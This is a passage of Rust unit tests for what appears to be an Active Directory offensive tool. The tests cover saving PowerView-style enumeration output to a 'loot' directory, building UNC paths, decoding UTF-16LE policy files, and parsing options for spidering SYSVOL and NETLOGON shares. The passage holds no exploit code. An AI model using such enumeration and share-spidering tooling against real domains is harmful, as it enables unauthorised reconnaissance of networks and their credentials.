                user_details: vec![overthrone_reaper::powerview::UserDetailedInfo {
                    sam_account_name: "alice".to_string(),
                    distinguished_name: "CN=Alice,CN=Users,DC=example,DC=local".to_string(),
                    sid: "S-1-5-21-1-2-3-1001".to_string(),
                    pwd_last_set: "13371337".to_string(),
                    last_logon: "0".to_string(),
                    member_of: vec!["CN=Domain Users,CN=Users,DC=example,DC=local".to_string()],
                    properties: HashMap::new(),
                }],
            }),
            adcs_templates: Vec::new(),
        };

        let written_files = persist_enumeration_results(&result, &loot_root)
            .expect("should write enumeration results to temp loot directory");

        assert!(loot_root.join("enumeration_results.json").exists());
        assert!(loot_root.join("powerview_results.json").exists());
        assert_eq!(written_files.len(), 2);

        let powerview_json = std::fs::read_to_string(loot_root.join("powerview_results.json"))
            .expect("powerview artifact should be readable");
        assert!(powerview_json.contains("Default Domain Policy"));
        assert!(powerview_json.contains("alice"));

        let _ = std::fs::remove_dir_all(&loot_root);
    }

    /// Every path the SMB commands print must be a real UNC path: the old
    /// `smb shell` `pwd` glued host and share together (`\\hostSYSVOL`).
    #[test]
    fn unc_renders_host_share_and_nested_path() {
        assert_eq!(
            unc("192.168.5.245", "SYSVOL", ""),
            r"\\192.168.5.245\SYSVOL"
        );
        assert_eq!(
            unc("192.168.5.245", "SYSVOL", "LAINOSCP.local/Policies"),
            r"\\192.168.5.245\SYSVOL\LAINOSCP.local\Policies"
        );
        // A path that already uses separators (or a leading one) must not
        // produce doubled backslashes.
        assert_eq!(
            unc("host", "C$", "\\Windows\\Temp"),
            r"\\host\C$\Windows\Temp"
        );
        assert_eq!(unc("host", "C$", "/"), r"\\host\C$");
    }

    #[test]
    fn human_size_keeps_the_value_and_scales_the_unit() {
        assert_eq!(human_size(0), "0 B");
        assert_eq!(human_size(22), "22 B");
        assert_eq!(human_size(1024), "1.0 KiB");
        assert_eq!(human_size(3794), "3.7 KiB");
        assert_eq!(human_size(1_048_576), "1.0 MiB");
    }

    /// Windows writes policy/registry text as UTF-16LE; a UTF-8-only search
    /// silently misses every match inside it.
    #[test]
    fn decode_text_reads_utf16le_policy_files() {
        let utf16: Vec<u8> = "[Unicode]\r\nPasswordComplexity=1"
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        let mut with_bom = vec![0xFF, 0xFE];
        with_bom.extend_from_slice(&utf16);

        assert!(looks_utf16le(&with_bom));
        // No BOM, but the high bytes are zero: still UTF-16LE ASCII.
        assert!(looks_utf16le(&utf16));
        assert!(decode_text(&with_bom).contains("PasswordComplexity=1"));
        assert!(
            decode_text(&utf16)
                .to_lowercase()
                .contains("passwordcomplexity=1")
        );

        // Plain UTF-8 must be untouched, and binary must not panic.
        assert!(!looks_utf16le(b"plain ascii text here"));
        assert_eq!(
            decode_text(b"plain ascii text here"),
            "plain ascii text here"
        );
        assert!(!decode_text(&[0x00, 0xFF, 0x10]).is_empty());
    }

    #[test]
    fn dialect_label_names_the_negotiated_dialect() {
        assert_eq!(dialect_label(0x0311), "SMB 3.1.1");
        assert_eq!(dialect_label(0x0302), "SMB 3.0.2");
        assert_eq!(dialect_label(0x0210), "SMB 2.1");
        assert_eq!(dialect_label(0x9999), "0x9999");
    }

    /// `spider` must not filter by default: with no `--extensions` the walk is
    /// supposed to report every file, including ones with no extension at all.
    #[test]
    fn spider_defaults_to_no_extension_filter() {
        let cli = parse_cli(&["ovt", "smb", "spider", "-t", "192.168.5.245"]);
        match *cli.command {
            Commands::Smb {
                action:
                    SmbAction::Spider {
                        ref extensions,
                        ref share,
                        max_depth,
                        show_dirs,
                        ..
                    },
            } => {
                assert!(extensions.is_empty(), "no default extension filter");
                assert!(share.is_none(), "shares come from the server by default");
                assert_eq!(max_depth, 10);
                assert!(!show_dirs);
            }
            _ => panic!("expected Smb::Spider"),
        }
    }

    #[test]
    fn spider_accepts_extensions_shares_and_depth() {
        let cli = parse_cli(&[
            "ovt",
            "smb",
            "spider",
            "-t",
            "192.168.5.245",
            "-e",
            ".txt,.inf",
            "-s",
            "SYSVOL,NETLOGON",
            "--max-depth",
            "3",
            "--show-dirs",
        ]);
        match *cli.command {
            Commands::Smb {
                action:
                    SmbAction::Spider {
                        ref extensions,
                        ref share,
                        max_depth,
                        show_dirs,
                        ..
                    },
            } => {
                assert_eq!(extensions, ".txt,.inf");
                assert_eq!(share.as_deref(), Some("SYSVOL,NETLOGON"));
                assert_eq!(max_depth, 3);
                assert!(show_dirs);
            }
            _ => panic!("expected Smb::Spider"),
        }
    }
}
